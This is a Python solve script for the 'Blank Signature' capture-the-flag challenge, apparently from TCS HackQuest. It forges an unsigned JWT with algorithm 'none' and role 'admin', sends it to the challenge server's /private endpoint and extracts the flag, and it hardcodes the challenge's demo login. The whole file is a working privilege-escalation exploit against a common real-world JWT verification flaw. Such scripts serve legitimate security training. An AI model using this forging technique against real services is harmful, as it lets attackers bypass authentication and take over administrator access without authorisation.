#!/usr/bin/env python3
"""Blank Signature — TCS HackQuest

JWT `alg:none` privilege escalation.

The login flow hands out an HS256 token for `role: user` with a 60 second
lifetime. The verifier trusts the algorithm named in the token header, so a
token that says `"alg": "none"` and carries no signature is accepted as-is.
Self-assert `role: admin` and the same `/private` endpoint returns the flag.

Usage:
    python3 solve.py                 # forge admin, print current flag
    python3 solve.py --show-user     # show the normal user view first
    python3 solve.py --save out.html # also write the admin page to disk
"""

import argparse
import base64
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://challenge.tcshackquest.com:14559"
DEMO_USER = "cyberpunk"
DEMO_PASS = "edgerunners"
FLAG_RE = re.compile(r"HQ\d*\{[^}]+\}")


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge(role: str = "admin", username: str = DEMO_USER, ttl: int = 86400) -> str:
    """Build an unsigned JWT (alg=none, empty signature)."""
    now = int(time.time())
    header = {"alg": "none", "typ": "JWT"}
    payload = {"username": username, "role": role, "iat": now, "exp": now + ttl}
    return (
        b64url(json.dumps(header, separators=(",", ":")).encode())
        + "."
        + b64url(json.dumps(payload, separators=(",", ":")).encode())
        + "."
    )


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def login() -> str | None:
    """Log in with the demo creds and return the user token (no redirect)."""
    data = urllib.parse.urlencode(
        {"username": DEMO_USER, "password": DEMO_PASS}
    ).encode()
    req = urllib.request.Request(BASE + "/auth", data=data)
    opener = urllib.request.build_opener(NoRedirect)
    try:
        resp = opener.open(req, timeout=10)
    except urllib.error.HTTPError as exc:  # 302 is surfaced as HTTPError
        resp = exc
    set_cookie = resp.headers.get("Set-Cookie", "")
    match = re.search(r"token=([^;]+)", set_cookie)
    return match.group(1) if match else None


def get_private(token: str) -> tuple[int, str]:
    req = urllib.request.Request(
        BASE + "/private", headers={"Cookie": "token=" + token, "Cache-Control": "no-cache"}
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, resp.read().decode(errors="replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode(errors="replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--show-user", action="store_true", help="show the normal user dashboard first")
    ap.add_argument("--save", metavar="FILE", help="save the admin page HTML")
    args = ap.parse_args()

    if args.show_user:
        user_token = login()
        if not user_token:
            print("[-] demo login failed", file=sys.stderr)
            return 1
        status, body = get_private(user_token)
        print(f"[*] user role -> HTTP {status}")
        print(re.search(r"logged in as[^<]*", body).group(0) if "logged in as" in body else body[:200])

    token = forge("admin")
    print("[*] forged token:", token[:60] + "...")
    status, body = get_private(token)
    print(f"[*] /private with alg=none admin token -> HTTP {status}")

    flags = FLAG_RE.findall(body)
    if args.save:
        with open(args.save, "w", encoding="utf-8") as fh:
            fh.write(body)
        print(f"[*] saved {args.save}")

    if not flags:
        print("[-] no flag in response", file=sys.stderr)
        return 1
    print("[+] FLAG:", flags[0])
    print("[!] the server re-mints the flag roughly every 20 seconds;")
    print("    re-run this script immediately before submitting.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
